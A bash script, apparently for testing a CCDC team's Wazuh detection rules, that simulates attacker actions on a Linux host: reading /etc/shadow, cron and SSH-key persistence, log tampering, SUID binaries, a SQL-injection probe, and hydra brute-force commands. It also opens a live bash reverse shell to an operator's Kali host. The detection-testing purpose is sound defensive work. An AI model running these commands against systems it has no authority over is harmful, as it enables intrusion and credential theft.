#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/lib/common.sh"

require_root

KALI_IP="${1:-}"
if [[ -z "$KALI_IP" ]]; then
    read -r -p "Enter Kali IP (for reverse shell / network tests): " KALI_IP
fi
LINUX_IP="$(hostname -I | awk '{print $1}')"

pause_for_kali() {
    local prompt="$1"
    printf '\n[KALI ACTION] %s\n' "$prompt"
    read -r -p "Press Enter once done on Kali (or type 'skip' to skip): " ans
    [[ "${ans,,}" != "skip" ]]
}

log_step "1. Host Discovery (102013)"
whoami >/dev/null
uname -a >/dev/null
cat /etc/passwd >/dev/null
ss -tulpn >/dev/null
log_ok "Discovery commands executed."

log_step "2. Temp-Directory & Hidden Dot-Directory Execution (102008, 102022)"
for tmpdir in /tmp /dev/shm /var/tmp; do
    printf '#!/bin/sh\nid >/dev/null\n' > "${tmpdir}/redteam_bin.sh"
    chmod +x "${tmpdir}/redteam_bin.sh"
    "${tmpdir}/redteam_bin.sh"
    rm -f "${tmpdir}/redteam_bin.sh"
done

mkdir -p /tmp/.ccdc_hidden
printf '#!/bin/sh\nid >/dev/null\n' > /tmp/.ccdc_hidden/run.sh
chmod +x /tmp/.ccdc_hidden/run.sh
/tmp/.ccdc_hidden/run.sh
rm -rf /tmp/.ccdc_hidden
LD_PRELOAD=/nonexistent_ccdc.so /bin/true 2>/dev/null || true
log_ok "Temp, hidden-dir, and LD_PRELOAD executions completed."

log_step "3. Script & FIFO Reverse Shell Pattern (102018)"
python3 -c 'import subprocess; subprocess.run(["/bin/sh", "-c", "id >/dev/null"])'
mkfifo /tmp/ccdc_revshell_fifo
rm -f /tmp/ccdc_revshell_fifo
log_ok "Script/FIFO revshell tests completed."

log_step "4. Persistence, su to root & Account Manipulation (102001, 102004, 102006, 102010, 102030)"
su - root -c "id >/dev/null" 2>/dev/null || true
touch /etc/cron.d/redteam_test
useradd testred 2>/dev/null || true
mkdir -p /root/.ssh
touch /root/.ssh/authorized_keys
mkdir -p /var/spool/cron
touch /var/spool/cron/redteam_test
sleep 2
rm -f /etc/cron.d/redteam_test /var/spool/cron/redteam_test
userdel testred 2>/dev/null || true
find /root/.ssh -maxdepth 1 -name authorized_keys -empty -delete 2>/dev/null || true
log_ok "Persistence & user tests completed and cleaned up."

log_step "5. /etc/shadow Read & SUID Abuse (102012)"
cat /etc/shadow >/dev/null
cp /bin/true /tmp/suid_test
chmod +s /tmp/suid_test
rm -f /tmp/suid_test
log_ok "Shadow & SUID tests completed."

log_step "6. Archive Staging (102014)"
tar -czf /tmp/loot_test.tar.gz /etc/passwd 2>/dev/null
rm -f /tmp/loot_test.tar.gz
log_ok "Archive staging test completed."

log_step "7. Package Management (102005)"
if command -v apt-get >/dev/null 2>&1; then
    apt-get install -y -qq sl >/dev/null 2>&1 && apt-get remove -y -qq sl >/dev/null 2>&1 || true
fi
log_ok "Package management test completed."

log_step "8. Tampering, Rootkit, Download, Keylogger & Password Audit (102031, 102032, 102033, 102034, 102038)"
touch /var/log/ccdc_test_tamper.log
truncate -s 0 /var/log/ccdc_test_tamper.log >/dev/null 2>&1 || true
rm -f /var/log/ccdc_test_tamper.log
/usr/sbin/modprobe -n dummy >/dev/null 2>&1 || /sbin/modprobe -n dummy >/dev/null 2>&1 || true
curl -s -o /tmp/ccdc_dl_test http://127.0.0.1:9 >/dev/null 2>&1 || true
rm -f /tmp/ccdc_dl_test
if command -v strace >/dev/null 2>&1; then
    strace -p 999999 >/dev/null 2>&1 || true
else
    ls /dev/input/event0 >/dev/null 2>&1 || true
fi
passwd -S root >/dev/null 2>&1 || true
log_ok "Tampering, LKM, download, keylogger, and password audit tests completed."

log_step "9. Service/FW Tamper, Sniffer & System Binary FIM (102020, 102021, 102035)"
systemctl stop ccdc-nonexistent.service >/dev/null 2>&1 || true
if command -v tcpdump >/dev/null 2>&1; then
    timeout 2 tcpdump -c 1 -i any >/dev/null 2>&1 || true
fi
touch /usr/local/bin/ccdc_fim_test
sleep 2
rm -f /usr/local/bin/ccdc_fim_test
log_ok "Service/FW tamper, sniffer, and sys binary FIM tests completed."

log_step "10. Conditional Service & Config FIM Tests (102007, 102011, 102015, 102016, 102029, 102037, 102040)"
if [[ -d /var/www/html ]]; then
    touch /var/www/html/ccdc_test.php
    sleep 2
    rm -f /var/www/html/ccdc_test.php
fi
if id www-data >/dev/null 2>&1; then
    su -s /bin/sh www-data -c 'id >/dev/null' 2>/dev/null || true
fi
if ss -tln 2>/dev/null | grep -q ':80 '; then
    for _ in 1 2 3 4 5 6; do
        curl -s "http://127.0.0.1/?id=1%20union%20select%201,2,3" >/dev/null 2>&1 || true
    done
fi
for cfgdir in /etc/postfix /etc/dovecot /opt/splunk/etc; do
    if [[ -d "$cfgdir" ]]; then
        touch "${cfgdir}/ccdc_test.cf"
        sleep 2
        rm -f "${cfgdir}/ccdc_test.cf"
    fi
done
if [[ -f /etc/aliases ]]; then
    cp -a /etc/aliases /tmp/ccdc_aliases.bak
    echo "# ccdc_test" >> /etc/aliases
    sleep 2
    mv /tmp/ccdc_aliases.bak /etc/aliases
fi
touch /root/.forward
sleep 2
rm -f /root/.forward
if [[ -x /var/ossec/bin/agent_control ]]; then
    /var/ossec/bin/agent_control -r -u 000 >/dev/null 2>&1 || true
fi
log_ok "Conditional service, mail/Splunk FIM, and rootcheck tests completed."

SVC_CMDS=""
if ss -tln 2>/dev/null | grep -qE ':21\b'; then
    SVC_CMDS="${SVC_CMDS}  hydra -l fakeuser -P /usr/share/wordlists/fasttrack.txt -t 4 -f ftp://${LINUX_IP}      # 102023/102024 FTP\n"
fi
if ss -tln 2>/dev/null | grep -qE ':(25|143|993|587)\b'; then
    SVC_CMDS="${SVC_CMDS}  hydra -l fakeuser -P /usr/share/wordlists/fasttrack.txt -t 4 -f imap://${LINUX_IP}     # 102025/102026 Mail\n"
fi
if ss -tln 2>/dev/null | grep -qE ':9090\b'; then
    SVC_CMDS="${SVC_CMDS}  hydra -l fakeuser -P /usr/share/wordlists/fasttrack.txt -t 4 -f https-get://${LINUX_IP}:9090  # 102027/102028 Cockpit\n"
fi
if [[ -n "$SVC_CMDS" ]]; then
    pause_for_kali "$(printf "Detected service ports! Run on Kali:\n%b" "$SVC_CMDS")" || true
else
    log_warn "No FTP (21), Mail (25/143/993), or Cockpit (9090) ports listening; skipping 102023-102028."
fi

if pgrep -x 'master|dovecot|vsftpd|proftpd|splunkd' >/dev/null 2>&1; then
    read -r -p "Mail/FTP/Splunk daemon detected (102039). Test daemon->shell manually if desired, then press Enter (or 'skip'): " _ans_svc || true
fi

if pause_for_kali "Start a listener on Kali:  nc -lvnp 4444"; then
    log_step "11. Reverse Shell Test (102009)"
    timeout 4 bash -c "bash -i >& /dev/tcp/${KALI_IP}/4444 0>&1" 2>/dev/null || true
    log_ok "Reverse shell test sent."
fi

pause_for_kali "Run SSH brute force & Nmap scan on Kali:
  hydra -l fakeuser -P /usr/share/wordlists/fasttrack.txt -t 4 -f ssh://${LINUX_IP}
  nmap -Pn -p 1-50 ${LINUX_IP}" || true

if [[ -f /etc/ssh/sshd_config ]]; then
    ORIG_PERMIT="$(grep -E '^#?PermitRootLogin' /etc/ssh/sshd_config | head -n1 || true)"
    read -r -p "Test Root SSH login (102003)? Temporarily sets PermitRootLogin yes (Enter=yes / 'skip'): " ans
    if [[ "${ans,,}" != "skip" ]]; then
        sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
        systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null || true
        pause_for_kali "Run on Kali:  ssh root@${LINUX_IP}" || true
        if [[ -n "$ORIG_PERMIT" ]]; then
            sed -i "s|^PermitRootLogin yes|${ORIG_PERMIT}|" /etc/ssh/sshd_config
        else
            sed -i 's/^PermitRootLogin yes/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config
        fi
        systemctl restart ssh 2>/dev/null || systemctl restart sshd 2>/dev/null || true
        log_ok "Reverted PermitRootLogin."
    fi
fi

log_step "Summary: Recent CCDC Rule IDs in alerts.log (if running on manager)"
if [[ -f /var/ossec/logs/alerts/alerts.log ]]; then
    grep -oE 'Rule: 102[0-9]{3}' /var/ossec/logs/alerts/alerts.log | sort -u || true
fi
log_ok "All Linux detection tests finished. Check Threat Hunting -> Events in the Dashboard."
